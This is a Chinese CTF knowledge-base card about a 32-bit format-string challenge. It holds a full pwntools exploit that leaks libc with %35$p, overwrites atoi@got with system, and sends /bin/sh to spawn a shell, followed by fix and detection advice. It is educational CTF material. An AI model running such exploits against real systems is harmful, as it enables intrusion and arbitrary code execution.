---
id: ctf-pwn-32bit-fmtstr-startmain-leak-atoi-got-to-system
title: 32 位格式化字符串 printf(&buf)（No PIE/Partial RELRO/Canary/NX）：%35$p 泄 __libc_start_main 减 0x18637 算 libc 基址，FmtStr 测偏移后 fmtstr_payload 把 atoi@got 覆写为 system，再喂 /bin/sh 给 atoi(&buf)
type: scenario
domain: ctf
path: ctf/pwn
technique: i386-fmtstr-startmain-leak-atoi-got-to-system
tags:
- ctf
- pwn
- format-string
- i386
- got-hijack
- fmtstr-payload
- libc-leak
- partial-relro
- no-pie
- atoi
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1492
  verified_at: '2026-12-21T23:33:32+08:00'
  notes: 已对照原文与 5 张截图核对：sub_80485CD 中 printf(&buf) 格式化字符串、保护 No PIE/Partial RELRO/Canary/NX、%35$p 泄 __libc_start_main 返回地址减 0x18637 算 libc 基址、FmtStr 探偏移、fmtstr_payload 覆写 atoi@got 为 system、age 输入 /bin/sh 触发 atoi→system，均与原文及截图一致；已小修 FmtStr 探测阶段描述、偏移表述与实证范围（截图止于 id/ls 输出）。与既有 32 位 printf@got 实例卡非同一条链，dedup 其余候选均为 related。
url: /docs/ctf/pwn/ctf-pwn-32bit-fmtstr-startmain-leak-atoi-got-to-system/
draft: false
kb_aliases:
- printf(&buf) 格式化字符串 GOT 覆写
- atoi@got 改 system
- '%35$p 泄漏 __libc_start_main'
- fmtstr_payload 覆写 atoi@got
- 格式化字符串泄 libc + atoi GOT 劫持
---

## 一句话结论

32 位小端 ELF 程序把用户输入的 name 缓冲区直接传给 `printf(&buf)`，形成栈上格式化字符串；程序 No PIE、Partial RELRO、有 Canary/NX，因此先用 `%35$p` 泄出栈上的 `__libc_start_main` 相关地址，减去 0x18637 得 libc 基址并加上 `libc.symbols['system']` 算出 `system` 真实地址，再用 pwntools `fmtstr_payload(FmtStr 偏移, {atoi@got: system_addr})` 把 `atoi` 的 GOT 项改成 `system`；随后程序对「age」输入调用 `atoi(buf)`，发送 `/bin/sh` 即变成 `system("/bin/sh")` 拿 shell。

## 原理

- **漏洞点**：`sub_80485CD` 中 `read(0, &buf, 0x40)` 读入 name 后执行 `puts("WELCOME "); printf(&buf);`——用户缓冲区被当作格式串，`%p/%s/%n` 全部生效（图片反编译已确认调用序列）。同一循环随后 `read(0, &buf, 0x40)` 读「age」并 `if (atoi(&buf) > 60) puts("OLD MEN!");`，`atoi` 是 PLT 导入函数、参数就是用户可控缓冲区首地址。
- **保护与可利用面**：checksec 图显示 i386-32-little、Partial RELRO（`.got.plt` 可写）、Canary found、NX enabled、No PIE（基址 0x8048000）。Canary 挡住栈溢出路线，但格式化字符串不需要动 canary；No PIE 让 `atoi@got` 地址固定可硬编码。
- **泄 libc**：栈上残留 `__libc_start_main+...` 返回地址（位于第 35 个参数位置），`%35$p` 直接打印；减去该返回地址相对 libc 基址的固定偏移（本例 libc 为 0x18637，即 exp 中 `base_addr(libc_start_main, 0x18637)`）得到 libc 基址，`base + libc.symbols['system']` 即 `system` 真实地址；libc 版本偏移用 `ELF('/lib/.../libc.so.6')` 或 libc database 核对。
- **任意写**：栈上格式串有 `%n` 任意写原语；pwntools `FmtStr(exec_fmt)` 自动探出格式串参数偏移（offset），`fmtstr_payload(offset, {atoi_got: system_addr})` 生成「地址前置 + 按字节对齐的 %c/%hn 宽度」写入载荷，把 4 字节 `system` 地址精确写进 `atoi@got`。
- **触发 system**：`atoi@got` 被改写后，程序随后在同一轮执行 `atoi(&buf)` 时从 GOT 取出 `system` 地址跳转，第一参数（i386 经栈传递）仍是 `&buf`，发送 `/bin/sh` 就等价 `system("/bin/sh")`；原 exp 是在覆盖后再发 `/bin/sh` 直接 interactive。

## 触发条件

- 存在 `printf(user_buf)`/同类函数把用户输入当格式串，且 `%n` 可用（未开 FORTIFY `_FORTIFY_SOURCE` 检查）。
- 二进制为 32 位 i386、No PIE（GOT 地址固定）、Partial/No RELRO（GOT 可写）；Canary/NX 存在不影响本条链。
- 栈上存在可泄的 libc 指针（`__libc_start_main` 返回地址等），能确定其参数位置（本例 35）与 libc 偏移。
- 存在被覆写 GOT 函数（如 `atoi`/`printf`/`puts`）的后续调用，且其第一个参数指向用户可控字符串（本例 `atoi(&buf)`）。

## 利用步骤

1. 拖入 IDA/反编译：main → `setbuf` ×3 → `sub_80485CD`；该函数 `puts("WANT PLAY[Y/N]")` → `getchar()==89` 后 `read(0,&buf,0x40)` 读 name → `printf(&buf)` → `read` 读 age → `atoi(&buf)>60` → 循环。
2. checksec：i386、Partial RELRO、Canary、NX、No PIE。
3. 用 pwntools `FmtStr(exec_fmt)`（同一进程内反复走 Y→name→读回显→age 发 `10` 回到菜单）自动探测格式串参数偏移。
4. 正式进程：`%35$p` 作为 name 发送，读回显中的 libc 指针，`libc_base = leak - 0x18637`，`system = libc_base + libc.symbols['system']`。
5. `payload2 = fmtstr_payload(autofmt.offset, {elf.got['atoi']: system_addr})` 作为 name 发送，完成 `atoi@got` 覆写；程序走到 age 输入时发送 `/bin/sh`，`atoi("/bin/sh")` 实际跳 `system("/bin/sh")`，`interactive()` 拿 shell。
6. 截图实证：覆盖后发 `id` 回显 uid/gid，再发 `ls` 列出目录文件（原文截图展示到 `id` 与 `ls` 输出为止）。

## PoC

```python
from pwn import *

context(arch='i386', os='linux', log_level='debug')
elf = ELF('./chall'); libc = ELF('./libc.so.6')
r = process('./chall')

def exec_fmt(payload):
    r.recvuntil('WANT PLAY[Y/N]\n'); r.sendline('Y')
    r.recvuntil('GET YOUR NAME:\n'); r.recvuntil('\n')
    r.sendline(payload)
    info = r.recv().splitlines()[1]
    r.sendline('10')
    return info
autofmt = FmtStr(exec_fmt)          # 自动探测偏移
r.close()

r = process('./chall')
r.recvuntil('WANT PLAY[Y/N]\n'); r.sendline('Y')
r.recvuntil('GET YOUR NAME:\n'); r.recvuntil('\n')
r.sendline('%35$p')                  # 泄 __libc_start_main 指针
leak = int(r.recv().splitlines()[1], 16)
libc_base = leak - 0x18637
system_addr = libc_base + libc.symbols['system']
r.sendline('10')

payload = fmtstr_payload(autofmt.offset, {elf.got['atoi']: system_addr})
r.recvuntil('WANT PLAY[Y/N]\n'); r.sendline('Y')
r.recvuntil('GET YOUR NAME:\n'); r.recvuntil('\n')
r.sendline(payload)
r.recv()
r.sendline('/bin/sh')               # atoi("/bin/sh") -> system("/bin/sh")
r.interactive()
```

无独立 exploit 文件；以上为原文 exp 的精简等价形式（原 exp 还含 `atoi_got_addr=elf.got['atoi']` 打印与本地 gdb `debug(addr='0x0804867E')` 辅助）。

## 变体与关联

- 关联：通用「%n 覆写 GOT 劫持函数调用」见 [[binary-pwn-format-string-got-hijack]]（其变体段已列 atoi@got→system、输入 /bin/sh）；多目标/大值 `%hhn` 写法见 [[binary-pwn-format-string-n-magic-overwrite-got-hijack-fmtstr-payload]]；同属 32 位全流程但走 GOT 泄 printf + LibcSearcher + printf@got 的实例见 [[ctf-pwn-32bit-fmtstr-offset-brute-printf-got-system-fmtstr-payload]]。
- 变体：泄漏位置因二进制栈布局不同需重测（`%p` 扫描 AAAA 标记定位；本二进制为第 35 项）；`__libc_start_main` 返回地址偏移随 libc 版本变化（本例 0x18637），需用对应 libc 符号表核对。
- 变体：GOT 目标可换 `printf@got`/`puts@got` 等；若不覆写 GOT 也可改返回地址或 `__free_hook`（glibc < 2.34）。
- 边界：Full RELRO/BIND_NOW 会让 GOT 只读、PIE 让地址随机化（需先泄漏基址）；`-D_FORTIFY_SOURCE=2` 编译的 `printf` 变 `__printf_chk` 会拒绝 `%n`；目标函数调用时第一参数不可控（如 `exit(0)`）则覆写后拿不到 shell。原文程序有 Canary+NX 但走的是格式化字符串而非栈溢出，未受其限。

## 检测与防御

- 修复：`printf("%s", buf)` 等固定格式串，不把用户输入当格式串；编译加 `-Wformat-security -Werror=format-security`、`-D_FORTIFY_SOURCE=2`。
- 加固：Full RELRO + BIND_NOW（GOT 只读）、PIE + ASLR、Canary、NX 全套开启；隐藏/加密导入表降低劫持面。
- 检测：输入大量 `%p`/`%n`/`%hhn` 组合；进程在 `printf`/`vfprintf` 内异常；GOT 区域运行期被改写；异常 `system`/`execve` 调用。
